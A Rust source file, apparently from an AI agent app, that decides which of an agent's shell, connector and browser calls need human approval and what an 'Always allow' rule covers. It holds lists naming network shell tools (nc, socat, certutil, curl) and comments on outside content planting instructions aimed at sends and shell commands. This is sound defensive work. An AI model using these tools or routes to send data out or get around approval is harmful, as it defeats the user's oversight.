    // Home autonomy switch, Skip included. `npm`/`pnpm`/`pip install` classify as Web, compound destructive+install
    // commands (e.g. `rm -rf node_modules && npm install`) as Destructive, and the rest as Term.
    ("install", Class::Web, &["install"]),
    ("install", Class::Term, &["install"]),
    ("install", Class::Destructive, &["install"]),
];

/// The scope a connector call needs, as the app stamped it from the stored row ([`crate::connectors::stamp_scope`]).
/// Missing or unknown is a send, never a read (#1051).
fn connector_scope(input: &Value) -> crate::connectors::Scope {
    input
        .get("scope")
        .and_then(|s| serde_json::from_value(s.clone()).ok())
        .unwrap_or(crate::connectors::Scope::Send)
}

/// The row's "Never ask for sends" as the app stamped it: only a JSON `true`.
fn never_asks_sends(input: &Value) -> bool {
    input.get("never_ask_sends") == Some(&Value::Bool(true))
}

/// #1051 rule 6 (slice 5b): a connector send holds like an [`ASK_BEFORE_CALLS`] row that needs no Pilot word. It
/// asks in Ask, Edits and Auto, and no rule answers it, unless its row has "Never ask for sends" on. Full autonomy (a
/// Skip run of the person's own, a Full access Pilot's run) never asks it ([`ApprovalHub::pilot_hold`]).
fn send_asks(tool: &str, input: &Value) -> bool {
    let send = connector_scope(input) == crate::connectors::Scope::Send && !never_asks_sends(input);
    tool == crate::connectors::APPROVAL_TOOL && (send || cut_before(input))
}

/// The app's stamp on a call that a turn cut in the middle had begun (`crate::steps`): nobody knows whether it went
/// through, so it holds like a send, under every rule, in every mode but full autonomy.
fn cut_before(input: &Value) -> bool {
    input.get("repeat") == Some(&Value::Bool(true))
}

/// What a call has to do with what is outside this computer, as (brings content in, acts there, where: a connector's
/// id, "" for anywhere else). A web call or a connector read brings in text nobody here wrote, which may carry
/// instructions for the agent. A connector's draft, write or send, a shell command not known safe and another MCP
/// server's tool are where a planted instruction aims.
fn outside(tool: &str, class: Class, input: &Value) -> (bool, bool, String) {
    let read = connector_scope(input) == crate::connectors::Scope::Read;
    let id = input.get("connector").and_then(Value::as_str);
    let command = !command_text(input).is_empty() || tool.starts_with("mcp__");
    match class {
        Class::Connector => (read, !read, id.unwrap_or_default().into()),
        Class::Web => (true, false, String::new()),
        Class::Term => (false, command, String::new()),
        _ => (false, false, String::new()),
    }
}

/// What the card of a call held for what the run read ([`outside`]) says after the call.
const READ_OUTSIDE: &str = ": this run has read outside content, so a yes covers this call only";

/// The `ask_before` word a call falls under ([`ASK_BEFORE_CALLS`]), if any of `words` holds it back.
fn asks_before(words: &[String], tool: &str, input: &Value, place: Place) -> Option<&'static str> {
    let connector = tool == crate::connectors::APPROVAL_TOOL;
    let text = match connector {
        true => ["connector", "tool", "name"]
            .map(|k| input.get(k).and_then(Value::as_str).unwrap_or(""))
            .join(" "),
        false => command_text(input).to_string(),
    };
    if text.is_empty() {
        return None;
    }
    let names: Vec<String> = text
        .split(|c: char| !c.is_alphanumeric())
        .map(str::to_lowercase)
        .collect();
    let class = classify_at(tool, input, place);
    let row = ASK_BEFORE_CALLS
        .iter()
        .find(|(w, c, set)| {
            words.iter().any(|x| x == w)
                && *c == class
                && (set.is_empty() || names.iter().any(|n| set.contains(&n.as_str())))
        })
        .map(|(w, _, _)| *w);
    let install = !connector && words.iter().any(|x| x == "install") && adds_a_package(&names);
    row.or(install.then_some("install"))
}

/// The acts a workspace's Allow kind covers: a shell command is one only when it is the command named here, as the
/// shell would run it ([`allowed_act`]). Each is narrower than its kind's [`ASK_BEFORE_CALLS`] row, which asks wherever
/// its word appears: an Ask may catch too much, an Allow must name the act. "email" and "spend" cover none: a send holds
/// whatever a rule says ([`send_asks`]), and so does a payment, a connector's send.
/// * install: a registry package added to this project, or this project's own packages: `npm install|i|add|ci`,
///   `pnpm install|i|add`, `yarn install|add`, `bun install|i|add` (each with no package, or registry names),
///   `pip install`, `pip3 install`, `uv add`, `cargo add` (with registry names). Not a local path, a git or other URL,
///   a global install (`-g`, `cargo install`, `brew`) or any option beyond saving it as a dev or exact dependency.
/// * publish: this project's package as it is: `npm|pnpm|yarn|bun|cargo publish`, alone or with `--dry-run`.
/// * delete: one GitHub item of this repository by its plain name or number: `gh issue|release|label|run|cache|gist|
///   variable delete <item>`, with `--yes`. Not a repository, a secret or a key.
const ALLOW_ACTS: &[(&str, &str, &[&str])] = &[
    ("install", "npm", &["install", "i", "add", "ci"]),
    ("install", "pnpm", &["install", "i", "add"]),
    ("install", "yarn", &["install", "add"]),
    ("install", "bun", &["install", "i", "add"]),
    ("install", "pip", &["install"]),
    ("install", "pip3", &["install"]),
    ("install", "uv", &["add"]),
    ("install", "cargo", &["add"]),
    ("publish", "npm", &["publish"]),
    ("publish", "pnpm", &["publish"]),
    ("publish", "yarn", &["publish"]),
    ("publish", "bun", &["publish"]),
    ("publish", "cargo", &["publish"]),
    (
        "delete",
        "gh",
        &[
            "issue", "release", "label", "run", "cache", "gist", "variable",
        ],
    ),
];

/// The options an install may carry: saving the package as a dev or exact dependency, upgrading it, turning install
/// scripts off (every JS install needs that), or not syncing the project (`uv add` needs that).
const INSTALL_OPTIONS: &[&str] = &[
    "-D",
    "-d",
    "--save-dev",
    "--dev",
    "-E",
    "--save-exact",
    "--exact",
    "-U",
    "--upgrade",
    "--ignore-scripts",
    "--no-sync",
];

/// The words each manager reads as a local archive, never a registry name, by its own rule, so an archive the agent wrote
/// is never installed unasked. Refused by shape, whether or not the file exists.
/// * npm, pnpm, yarn, bun: npm-package-arg's file name rule (`isFilename`: `.tgz`, `.tar.gz`, `.tar`).
/// * pip, pip3, uv: pip's `ARCHIVE_EXTENSIONS` (an sdist runs its own setup script).
const LOCAL_ARCHIVES: &[(&[&str], &[&str])] = &[
    (
        &["npm", "pnpm", "yarn", "bun"],
        &[".tgz", ".tar.gz", ".tar"],
    ),
    (
        &["pip", "pip3", "uv"],
        &[
            ".zip",
            ".whl",
            ".tar.bz2",
            ".tbz",
            ".tar.gz",
            ".tgz",
            ".tar",
            ".tar.xz",
            ".txz",
            ".tlz",
            ".tar.lz",
            ".tar.lzma",
        ],
    ),
];

/// A registry package as an install names it: a name (npm's may have one `@scope/`), and a version after `@` (`==` for
/// pip). Never a path, a URL, a git shorthand (`user/repo`), an alias (`npm:x`) or a local archive ([`LOCAL_ARCHIVES`]).
fn registry_package(word: &str, program: &str) -> bool {
    let lower = word.to_ascii_lowercase();
    let archive = LOCAL_ARCHIVES
        .iter()
        .any(|(ps, ends)| ps.contains(&program) && ends.iter().any(|e| lower.ends_with(e)));
    if archive {
        return false;
    }
    let name_char = |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.');
    let version_char =
        |c: char| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '^' | '~' | '=');
    let named = |n: &str| {
        n.chars().next().is_some_and(|c| c.is_ascii_alphanumeric()) && n.chars().all(name_char)
    };
    let versioned = |v: &str| !v.is_empty() && v.chars().all(version_char);
    if matches!(program, "pip" | "pip3" | "uv") {
        return match word.split_once("==") {
            Some((n, v)) => named(n) && versioned(v),
            None => named(word),
        };
    }
    let rest = match word.strip_prefix('@') {
        Some(r) if program != "cargo" => match r.split_once('/') {
            Some((scope, rest)) if named(scope) => rest,
            _ => return false,
        },
        Some(_) => return false,
        None => word,
    };
    let (n, v) = rest.split_once('@').unwrap_or((rest, ""));
    named(n) && (v.is_empty() || versioned(v))
}

/// Whether an install's package word names something in the run's folder `root`, as itself or as its name before the
/// version (`foo@1`, `@scope/kit@2`, `foo==1`): a folder, a file or a link, so a manager that would read it as a path
/// never installs what the agent wrote there. A run whose folder is not known could name anything, so it does.
fn names_a_path(word: &str, program: &str, root: Option<&std::path::Path>) -> bool {
    let Some(root) = root else {
        return true;
    };
    let name = match program {
        "pip" | "pip3" | "uv" => word.split_once("==").map_or(word, |(n, _)| n),
        _ => match word[1..].find('@') {
            Some(i) => &word[..i + 1],
            None => word,
        },
    };
    [word, name]
        .iter()
        .any(|p| root.join(p).symlink_metadata().is_ok())
}

/// The Allow kind whose act ([`ALLOW_ACTS`]) a call is, if any: only the shell tool's one plain command. Every character
/// is a letter, a digit, a space or one of `-_./@=^~`, so nothing is quoted, escaped, expanded, substituted, globbed,
/// brace-expanded, joined, redirected, continued or run in the background, and the words are what the shell passes. Its
/// program is named bare (no path, no assignment, no program that runs another), and every other word is its act's own.
/// An install names nothing in the run's folder `root` ([`names_a_path`]).
fn allowed_act(tool: &str, input: &Value, root: Option<&std::path::Path>) -> Option<&'static str> {
    if tool != "Bash" {
        return None;
    }
    let cmd = command_text(input);
    let plain = |c: char| {
        c.is_ascii_alphanumeric()
            || matches!(c, ' ' | '-' | '_' | '.' | '/' | '@' | '=' | '^' | '~')
    };
    if cmd.is_empty() || !cmd.chars().all(plain) {
        return None;
    }
    let words: Vec<&str> = cmd.split(' ').filter(|w| !w.is_empty()).collect();
    let (program, sub, rest) = match words.as_slice() {
        [program, sub, rest @ ..] => (*program, *sub, rest),
        _ => return None,
    };
    let (kind, _, _) = ALLOW_ACTS
        .iter()
        .find(|(_, p, subs)| *p == program && subs.contains(&sub))?;
    let covered = match *kind {
        "install" => {
            let mut packages = 0;
            let all = rest.iter().all(|w| {
                INSTALL_OPTIONS.contains(w) || {
                    packages += 1;
                    registry_package(w, program) && !names_a_path(w, program, root)
                }
            });
            // Every JS install runs scripts of this project, which the agent can edit: a bare one or `ci` all of them, a
            // named one npm's `dependencies` hooks, pnpm's `pnpm:devPreinstall`, and yarn's and bun's install scripts.
            // `uv add` syncs, which installs this project through its build system. So each is covered only with that off.
            let js = matches!(program, "npm" | "pnpm" | "yarn" | "bun");
            let own_off = match program {
                "uv" => rest.contains(&"--no-sync"),
                _ => !js || rest.contains(&"--ignore-scripts"),
            };
            let ci = sub == "ci";
            all && own_off
                && (packages > 0 || js)
                && !(ci && rest.iter().any(|w| *w != "--ignore-scripts"))
        }
        "publish" => rest.iter().all(|w| *w == "--dry-run"),
        "delete" => match rest {
            ["delete", item, tail @ ..] => {
                !item.starts_with('-')
                    && item
                        .chars()
                        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
                    && tail.iter().all(|w| matches!(*w, "--yes" | "-y"))
            }
            _ => false,
        },
        _ => false,
    };
    covered.then_some(*kind)
}

/// Whether a workspace's Allow for guardrail word `kind` covers any act ([`ALLOW_ACTS`]): "email" and "spend" cover
/// none, so an Allow for them never counts ([`crate::workspace_rules::allow_counts`]).
pub fn allow_covers(kind: &str) -> bool {
    ALLOW_ACTS.iter().any(|(k, ..)| *k == kind)
}

/// A package manager's short install verb, which says no "install": `npm i`, `npm ci`, `yarn add`, `pnpm add`,
/// `bun add`, `uv add`, `cargo add`. Read as a manager word followed by its verb, so `git add` and `npm run add` run.
fn adds_a_package(names: &[String]) -> bool {
    let words: Vec<&str> = names
        .iter()
        .map(String::as_str)
        .filter(|n| !n.is_empty())
        .collect();
    words.windows(2).any(|w| match w[0] {
        "npm" => matches!(w[1], "i" | "ci" | "add"),
        "pnpm" | "bun" => matches!(w[1], "i" | "add"),
        "yarn" | "uv" | "poetry" | "cargo" => w[1] == "add",
        _ => false,
    })
}

/// Whether a call can change a file: an edit tool, or a shell command that is not only reads, searches and the project's
/// own checks (a redirection, a copy, code the agent hands an interpreter, a command not known here).
fn changes_files(tool: &str, input: &Value, place: Place) -> bool {
    const RUNS: &[&str] = &[
        "python", "python3", "py", "node", "npm", "pnpm", "yarn", "npx", "cp", "curl", "wget",
    ];
    if is_edit_tool(tool) {
        return true;
    }
    let cmd = command_text(input);
    if cmd.is_empty() {
        return false;
    }
    let shell = Shell::of(tool);
    classify_command(cmd, shell, place) != Class::SafeTerm
        || shell_parts(cmd, shell).is_none_or(|parts| {
            parts.iter().any(|p| {
                p.words.split_first().is_some_and(|(name, args)| {
                    let a: Vec<&str> = args.iter().map(|w| w.text.as_str()).collect();
                    let n = command_name(name, shell);
                    RUNS.contains(&n.as_str()) && test_or_build(&n, &a).is_none()
                })
            })
        })
}

/// The file names (lower case, no folder) a call writes as the hub reads it: an edit tool's paths, and a shell command's
/// redirections, `tee` and PowerShell writers, and the arguments of `cp`.
fn written_names(tool: &str, input: &Value) -> Vec<String> {
    let base = |p: &str| p.rsplit(['/', '\\']).next().unwrap_or(p).to_lowercase();
    if is_edit_tool(tool) {
        return edit_paths(input)
            .unwrap_or_default()
            .iter()
            .map(|p| base(p))
            .collect();
    }
    let shell = Shell::of(tool);
    let mut out = vec![];
    for p in shell_parts(command_text(input), shell).unwrap_or_default() {
        out.extend(p.writes.iter().map(|w| base(&w.text)));
        out.extend(
            writer_targets(&p.words, shell)
                .unwrap_or_default()
                .iter()
                .map(|f| base(f)),
        );
        if p.words
            .first()
            .is_some_and(|n| command_name(n, shell) == "cp")
        {
            out.extend(
                p.words[1..]
                    .iter()
                    .filter(|w| !w.text.starts_with('-'))
                    .map(|w| base(&w.text)),
            );
        }
    }
    out
}

/// Whether a command runs a file the run wrote ([`written_names`]) as its program or through an interpreter, outside the
/// project's own test or build runner.
fn runs_written(tool: &str, input: &Value, written: &HashSet<String>) -> bool {
    let shell = Shell::of(tool);
    let hit = |w: &str| written.contains(&w.rsplit(['/', '\\']).next().unwrap_or(w).to_lowercase());
    shell_parts(command_text(input), shell).is_some_and(|parts| {
        parts.iter().any(|p| {
            let Some((name, args)) = p.words.split_first() else {
                return false;
            };
            let n = command_name(name, shell);
            let a: Vec<&str> = args.iter().map(|w| w.text.as_str()).collect();
            let interpreter = matches!(n.as_str(), "python" | "python3" | "py" | "node");
            test_or_build(&n, &a).is_none()
                && (hit(&name.text) || (interpreter && a.iter().any(|x| hit(x))))
        })
    })
}

/// What a Pilot's profile does to a call before the mode is asked ([`ApprovalHub::set_run_pilot`]).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Hold {
    ReadOnly,
    /// An `ask_before` word names it: it asks every time.
    AskBefore,
    /// A connector send ([`send_asks`]): it asks until an "Always allow" for that connector's sends answers it.
    Send,
    /// A call a cut turn had begun ([`cut_before`]): it asks every time.
    Repeat,
    /// The workspace's Rules card says Ask for its kind: it asks every time, in every mode.
    Rule,
}

/// The tools an agent CLI asks the person a question with (`asks::VENDOR_ASK_TOOLS`): only the person answers them.
pub const VENDOR_ASKS: &[&str] = &crate::asks::VENDOR_ASK_TOOLS;
/// Claude Code's tool for leaving its plan mode: the plan's go-ahead, which the person gives in every mode.
pub const PLAN_EXIT: &str = "ExitPlanMode";
/// What a run nobody can answer is told when its agent asks the person a question.
pub const NOBODY_TO_ANSWER: &str = "Nobody is here to answer; go on with your best judgment.";

/// What a mode does with a class of call. Auto's yes to an edit holds only inside the run's folder:
/// [`ApprovalHub::request`] asks about an edit anywhere else.
pub fn policy(mode: Mode, class: Class) -> Policy {
    use Class::*;
    match (mode, class) {
        (_, Destructive | Control) => Policy::Ask,
        (_, Read) => Policy::Allow,
        (Mode::Skip, _) => Policy::Allow,
        (Mode::Auto, Edit | SafeTerm) | (Mode::Edits, Edit) => Policy::Allow,
        _ => Policy::Ask,
    }
}

/// Commands an "Always allow" rule is never a prefix for ([`rule_prefix`]), beside [`RUNNERS`], [`SCRIPT_RUNNERS`],
/// [`SHELLS`] and [`SQL_CLIENTS`]: what they do is code written in their arguments or input, the project's own code,
/// another command they run now or later, data they send off the machine, or a file they write wherever they are told.
/// Their rule is the exact command the card showed. Names as [`run_name`] gives them.
const EXACT_RULES: &[&str] = &[
    // Interpreters, script hosts and editors that run commands.
    "python",
    "py",
    "pypy",
    "node",
    "nodejs",
    "deno",
    "bun",
    "ruby",
    "irb",
    "perl",
    "php",
    "lua",
    "luajit",
    "rscript",
    "julia",
    "java",
    "javaw",
    "jshell",
    "kotlin",
    "scala",
    "groovy",
    "swift",
    "elixir",
    "erl",
    "escript",
    "runghc",
    "runhaskell",
    "ghci",
    "ocaml",
    "tclsh",
    "wish",
    "osascript",
    "wscript",
    "cscript",
    "mshta",
    "rundll32",
    "regsvr32",
    "msiexec",
    "awk",
    "gawk",
    "mawk",
    "nawk",
    "sed",
    "gsed",
    "vim",
    "nvim",
    "vi",
    "ex",
    "emacs",
    "tsx",
    "ts-node",
    "vite-node",
    "expect",
    "rails",
    // Shells' ways to run text (POSIX shells are `SHELLS`).
    "powershell",
    "pwsh",
    "cmd",
    "eval",
    "source",
    ".",
    "iex",
    "invoke-expression",
    "invoke-command",
    "icm",
    "start-job",
    "start-threadjob",
    "invoke-item",
    "ii",
    "add-type",
    "wsl",
    // Commands that run another command, now or later.
    "xargs",
    "find",
    "fd",
    "at",
    "batch",
    "crontab",
    "schtasks",
    "register-scheduledtask",
    "systemd-run",
    "script",
    "tmux",
    "screen",
    "entr",
    "nodemon",
    "watchexec",
    "concurrently",
    // Package managers, task, test and build runners, containers: they run the project's code.
    "npm",
    "pnpm",
    "yarn",
    "cargo",
    "rustup",
    "go",
    "dotnet",
    "make",
    "gmake",
    "nmake",
    "mingw32-make",
    "just",
    "task",
    "rake",
    "gradle",
    "gradlew",
    "mvn",
    "mvnw",
    "ant",
    "sbt",
    "lein",
    "mix",
    "rebar3",
    "pip",
    "pipx",
    "uv",
    "uvx",
    "poetry",
    "pipenv",
    "pdm",
    "hatch",
    "conda",
    "mamba",
    "micromamba",
    "bundle",
    "bundler",
    "gem",
    "rye",
    "tox",
    "nox",
    "pytest",
    "py.test",
    "jest",
    "vitest",
    "mocha",
    "ava",
    "playwright",
    "cypress",
    "karma",
    "phpunit",
    "rspec",
    "composer",
    "cabal",
    "stack",
    "ctest",
    "cmake",
    "meson",
    "ninja",
    "bazel",
    "bazelisk",
    "turbo",
    "nx",
    "lerna",
    "docker",
    "docker-compose",
    "podman",
    "nerdctl",
    "kubectl",
    "helm",
    "vagrant",
    "terraform",
    "pulumi",
    "ansible",
    "ansible-playbook",
    // Network clients: their arguments are what they send.
    "curl",
    "wget",
    "invoke-webrequest",
    "iwr",
    "invoke-restmethod",
    "irm",
    "start-bitstransfer",
    "bitsadmin",
    "certutil",
    "nc",
    "ncat",
    "netcat",
    "socat",
    "telnet",
    "ftp",
    "sftp",
    "scp",
    "rsync",
    "nslookup",
    "dig",
    "host",
    "ping",
    "gh",
    "aws",
    "gcloud",
    "az",
    "openssl",
    // Write a file wherever they are told, or run a command an option names (`tar --to-command`, `rg --pre`).
    "cp",
    "mv",
    "tee",
    "ln",
    "install",
    "copy-item",
    "move-item",
    "set-content",
    "add-content",
    "out-file",
    "tar",
    "zip",
    "unzip",
    "7z",
    "rg",
    "less",
    "more",
    "man",
];

/// `git` subcommands whose rule is the exact command: they run a command given to them (`bisect run`, `rebase --exec`,
/// `submodule foreach`, `difftool -x`, `hook run`), set one for later (`config`: an alias, a pager), or send to another
/// machine (`send-email`, `request-pull`, `archive --remote`, `clone`, `ls-remote`, `daemon`).
const GIT_EXACT: &[&str] = &[
    "bisect",
    "rebase",
    "submodule",
    "difftool",
    "mergetool",
    "config",
    "hook",
    "send-email",
    "request-pull",
    "archive",
    "clone",
    "ls-remote",
    "daemon",
    "instaweb",
    "filter-branch",
    "filter-repo",
];

/// Options of any `git` command that run a command or write a file where they are told (`git fetch --upload-pack=..`,
/// `git log --output=..`, `git grep -O<pager>`): a git command with one of them keeps its exact command as its rule.
const GIT_RUNS: &[&str] = &[
    "--upload-pack",
    "--receive-pack",
    "--exec",
    "--extcmd",
    "--ext-diff",
    "--output",
    "--config",
    "--template",
    "--open-files-in-pager",
    "-c",
    "-O",
];

/// A command run by its file: by a path (`./run.sh`, `bin/rails`) or by a script's name (`build.ps1`).
const SCRIPT_FILES: &[&str] = &[
    ".sh", ".bash", ".zsh", ".ps1", ".psm1", ".py", ".pyw", ".js", ".mjs", ".cjs", ".ts", ".rb",
    ".pl", ".php", ".lua", ".bat", ".cmd", ".vbs", ".jar",
];

/// Whether an "Always allow" rule for a command run by `name` ([`run_name`]) is only ever its exact command: a name in
/// [`EXACT_RULES`], [`RUNNERS`], [`SCRIPT_RUNNERS`], [`SHELLS`] or [`SQL_CLIENTS`], with or without a version after it
/// (`python3.12`, `pip3`).
fn exact_rule_only(name: &str) -> bool {
    let bare = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    [name, bare].iter().any(|n| {
        [EXACT_RULES, RUNNERS, SCRIPT_RUNNERS, SHELLS, SQL_CLIENTS]
            .iter()
            .any(|set| set.contains(n))
    })
}

/// A call's shell command, trimmed ("" for a call with none).
fn command_text(input: &Value) -> &str {
    input
        .get("command")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .trim()
}

/// What an "Always allow" rule for the command `cmd` keeps when it may answer the same command with other arguments:
/// its first two words (its one word, for a one-word command). Only for one plain command with nothing else to run, as
/// the shell reader finds it ([`shell_parts`] and [`commands`]): no list or pipe, no substitution, subshell, group or
/// background `&`, no here-document or here-string, no file a redirection writes or reads. Its name is written plainly
/// (no quote, expansion, assignment or keyword before it), is no script run by its file ([`SCRIPT_FILES`]) and no command
/// that runs code or sends data ([`exact_rule_only`], [`GIT_EXACT`], [`GIT_RUNS`]); and its second word is plain and not
/// an option (`git -c ..`, `ls -la`), which would leave the rule only the command's name. `None`: the rule is the exact
/// command.
fn rule_prefix(cmd: &str, shell: Shell) -> Option<String> {
    let real = |p: &&Part| !(p.words.is_empty() && p.writes.is_empty());
    let parts = shell_parts(cmd, shell)?;
    let parts: Vec<&Part> = parts.iter().filter(real).collect();
    let [one] = parts[..] else {
        return None;
    };
    let script = commands(cmd, shell, 0)?;
    if !one.writes.is_empty()
        || !one.reads.is_empty()
        || !script.inner.is_empty()
        || script.parts.iter().filter(real).count() != 1
        || script.parts.iter().any(|p| p.input.is_some())
    {
        return None;
    }
    let words = &one.words;
    if command_start(words, shell == Shell::PowerShell).0.len() != words.len() {
        return None;
    }
    let plain = |w: &Word| !w.quoted && !w.dynamic;
    let (head, rest) = words.split_first()?;
    let name = run_name(head)?;
    let text = head.text.to_ascii_lowercase();
    let script_file = text.contains(['/', '\\']) || SCRIPT_FILES.iter().any(|x| text.ends_with(x));
    if !plain(head) || matches!(text.as_str(), "{" | "}") || script_file || exact_rule_only(&name) {
        return None;
    }
    if name == "git" {
        let runs = |w: &Word| {
            GIT_RUNS.iter().any(|o| {
                w.text == *o
                    || w.text.starts_with(&format!("{o}="))
                    || (*o == "-O" && w.text.starts_with(o))
            })
        };
        if rest
            .first()
            .is_some_and(|s| GIT_EXACT.contains(&s.text.as_str()))
            || rest.iter().any(runs)
        {
            return None;
        }
    }
    match rest.first() {
        None => Some(head.text.clone()),
        Some(w) if plain(w) && !w.text.starts_with('-') => {
            Some(format!("{} {}", head.text, w.text))
        }
        Some(_) => None,
    }
}

/// Whether `rule` is an "Always allow" of connector `id`: `connector:<id>:<anything>` or the old `connector:<id>`, never
/// one of an id that only starts the same. Disconnect drops them all, so a connector added again under the id asks again.
pub fn is_connector_rule(rule: &str, id: &str) -> bool {
    rule_parts(rule)
        .1
        .strip_prefix("connector:")
        .and_then(|r| r.strip_prefix(id))
        .is_some_and(|r| r.is_empty() || r.starts_with(':'))
}

/// An "Always allow" rule kept for one Pilot only: `@<pilot id>/<key>`. A bare `key` is for every Pilot and agent,
/// existing and new (and every rule saved before scopes). [`rule_parts`] reads both.
pub fn pilot_rule(pilot: &str, key: &str) -> String {
    format!("@{pilot}/{key}")
}

/// A saved rule as (the Pilot it is kept for, `None` for every Pilot; its [`rule_key`]).
pub fn rule_parts(rule: &str) -> (Option<&str>, &str) {
    match rule.strip_prefix('@').and_then(|r| r.split_once('/')) {
        Some((pilot, key)) if !pilot.is_empty() => (Some(pilot), key),
        _ => (None, rule),
    }
}

/// The rule an "Always allow" keeps for a call that answers only itself (a destructive command, an edit outside the
/// folder or into `.git`, a path on another machine). It names everything that call's check read: an edit's tool, every
/// file it names and its `grantRoot`; a command whole; a file tool's paths (a Glob's pattern too); a browser step's host
/// and action. A relative path is kept joined to the run's folder (`root`), so the same words in another project do not
/// match. `None` when the call has no such rule (a path it cannot read, a relative path and no folder, any other tool):
/// no rule answers it and its card covers that call only.
fn exact_rule(tool: &str, input: &Value, root: Option<&std::path::Path>) -> Option<String> {
    let full = |p: &str| -> Option<String> {
        if p.is_empty() || p.starts_with('~') || p.contains('\0') {
            return None;
        }
        let path = std::path::Path::new(p);
        if network_path(p) {
            return Some(p.to_string());
        }
        let path = if path.is_absolute() {
            path.to_path_buf()
        } else {
            root?.join(path)
        };
        Some(lexical(&path).to_string_lossy().into_owned())
    };
    if is_edit_tool(tool) || tool == "edit" {
        let mut paths = edit_paths(input)?
            .iter()
            .map(|p| full(p))
            .collect::<Option<Vec<_>>>()?;
        if paths.is_empty() {
            return None;
        }
        paths.sort();
        let grant = match input.get("grantRoot") {
            None | Some(Value::Null) => String::new(),
            Some(Value::String(g)) => format!("\ngrantRoot {}", full(g)?),
            Some(_) => return None,
        };
        return Some(format!("{tool}:{}{grant}", paths.join("\n")));
    }
    let cmd = command_text(input);
    if !cmd.is_empty() {
        return Some(format!("{tool}:{cmd}"));
    }
    let text = |k: &str| input.get(k).and_then(Value::as_str);
    let keys: &[&str] = match tool {
        "Read" | "NotebookRead" | "LS" => &["file_path", "path", "notebook_path"],
        "Glob" => &["path", "pattern"],
        "Grep" => &["path"],
        "browser" => {
            let (host, action) = (text("host").filter(|h| !h.is_empty())?, text("action")?);
            return Some(format!("browser:{host} {action}"));
        }
        _ => return None,
    };
    let named = keys
        .iter()
        .filter(|k| input.get(**k).is_some_and(|v| !v.is_null()))
        .map(|k| text(k).and_then(&full))
        .collect::<Option<Vec<_>>>()?;
    (!named.is_empty()).then(|| format!("{tool}:{}", named.join("\n")))
}

/// Why a card's yes covers that call only: the card offers no "Always allow" and says this instead.
pub const ONCE_REMOTE: &str = "Asked for from another computer: a yes covers this call only.";
pub const ONCE_SECRET: &str =
    "Nova never keeps a yes to read a sign-in or key: a yes covers this read only.";
pub const ONCE_CAPPED: &str = "This workspace never keeps a yes: a yes covers this call only.";
pub const ONCE_WORD: &str = "This Pilot asks before this every time: a yes covers this call only.";
pub const ONCE_RULE: &str =
    "This workspace asks before this every time: a yes covers this call only.";
pub const ONCE_REPEAT: &str = "This call may already have run: a yes covers this call only.";
pub const ONCE_OUTSIDE: &str = "It came after content from outside: a yes covers this call only.";
pub const ONCE_ASK: &str = "A yes covers this call only.";
pub const ONCE_CONTROL: &str = "Computer use is allowed for this run only.";
pub const ONCE_TOOLS: &str = "This turns the tool on for this run only.";

/// What a card's "Always allow" may keep ([`ApprovalHub::always_terms`]).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct AlwaysTerms {
    /// Why a yes covers this call only; `None`: "Always allow" keeps a rule.
    pub once: Option<&'static str>,
    /// The asking run's Pilot, when the rule may be kept for it alone: (id, name).
    pub pilot: Option<(String, String)>,
    /// The scope picked on the card: true (the default) for this Pilot only, false for every Pilot.
    pub pilot_only: bool,
}

/// Key for "Always allow": per connector and scope (`connector:<id>:<scope>`), per domain for the browser (`browser:<host>`), the tool alone
/// for a call with no command (an edit), else the tool and what its command may be: the first two words of one plain
/// command, which answer that command with other arguments ([`rule_prefix`]), or else the exact command the card showed
/// (a command with more in it, one that runs code or sends data). The hub's `rule_answers` matches a call to it.
pub fn rule_key(tool: &str, input: &Value) -> String {
    // "Always allow" for a connector is per connector and scope (#1051 slice 5).
    if tool == crate::connectors::APPROVAL_TOOL {
        let id = input
            .get("connector")
            .and_then(Value::as_str)
            .unwrap_or_default();
        return format!("connector:{id}:{}", connector_scope(input).as_str());
    }
    // "Always allow" for the browser is per domain.
    if tool == "browser" {
        if let Some(h) = input
            .get("host")
            .and_then(Value::as_str)
            .filter(|h| !h.is_empty())
        {
            return format!("browser:{h}");
        }
    }
    let cmd = command_text(input);
    if cmd.is_empty() {
        return tool.to_string();
    }
    let rule = rule_prefix(cmd, Shell::of(tool)).unwrap_or_else(|| cmd.to_string());
    format!("{tool}:{rule}")
}

/// A question for the human.
#[derive(Debug, Clone, Serialize, PartialEq)]
pub struct ApprovalRequest {
    pub id: String,
    pub run_id: String,
    pub tool: String,
    pub input: Value,
    pub label: String,
}

/// The quiet activity row's label for a call a full-autonomy Pilot approved on its own (T55).
pub const ON_ITS_OWN: &str = "approved on its own";

/// The activity row a full-autonomy run logs instead of a card: "approved on its own: Write src/x.rs".
pub fn on_its_own_row(label: &str) -> AgentEvent {
    serde_json::from_value(serde_json::json!({
        "type": "step", "kind": "tool", "label": ON_ITS_OWN, "target": label, "status": "done"
    }))
    .expect("a step event")
}

/// An ACP tool kind (`ToolKind`, lowercased) as words: the verb before a target and the label with none.
fn acp_kind(tool: &str) -> Option<(&'static str, &'static str)> {
    Some(match tool {
        "read" => ("Read", "Read a file"),
        "edit" => ("Edit", "Edit a file"),
        "delete" => ("Delete", "Delete a file"),
        "move" => ("Move", "Move a file"),
        "search" => ("Search", "Search the files"),
        "execute" => ("Run", "Run a command"),
        "think" => ("Think", "Think it through"),
        "fetch" => ("Fetch", "Fetch a page"),
        "switchmode" => ("Switch to", "Switch mode"),
        _ => return None,
    })
}

pub fn label_for(tool: &str, input: &Value) -> String {
    if let Some(seq) = tool
        .strip_prefix("mcp__seq__")
        .or_else(|| tool.strip_prefix("mcp_seq_"))
    {
        let (label, target) = crate::event::mcp_call_phrase("seq", seq, input);
        return if target.is_empty() {
            label
        } else {
            format!("{label}: {target}")
        };
    }
    if matches!(tool, "" | "other") {
        let title = input
            .get("title")
            .and_then(Value::as_str)
            .map(str::trim)
            .filter(|t| !t.is_empty());
        return title
            .map(str::to_string)
            .unwrap_or_else(|| "Allow this action?".into());
    }
    if let Some((verb, alone)) = acp_kind(tool) {
        let field = |k: &str| {
            input
                .get(k)
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|t| !t.is_empty())
        };
        return match ["command", "file_path", "url", "path", "pattern"]
            .into_iter()
            .find_map(field)
        {
            Some(t) => format!("{verb} {t}"),
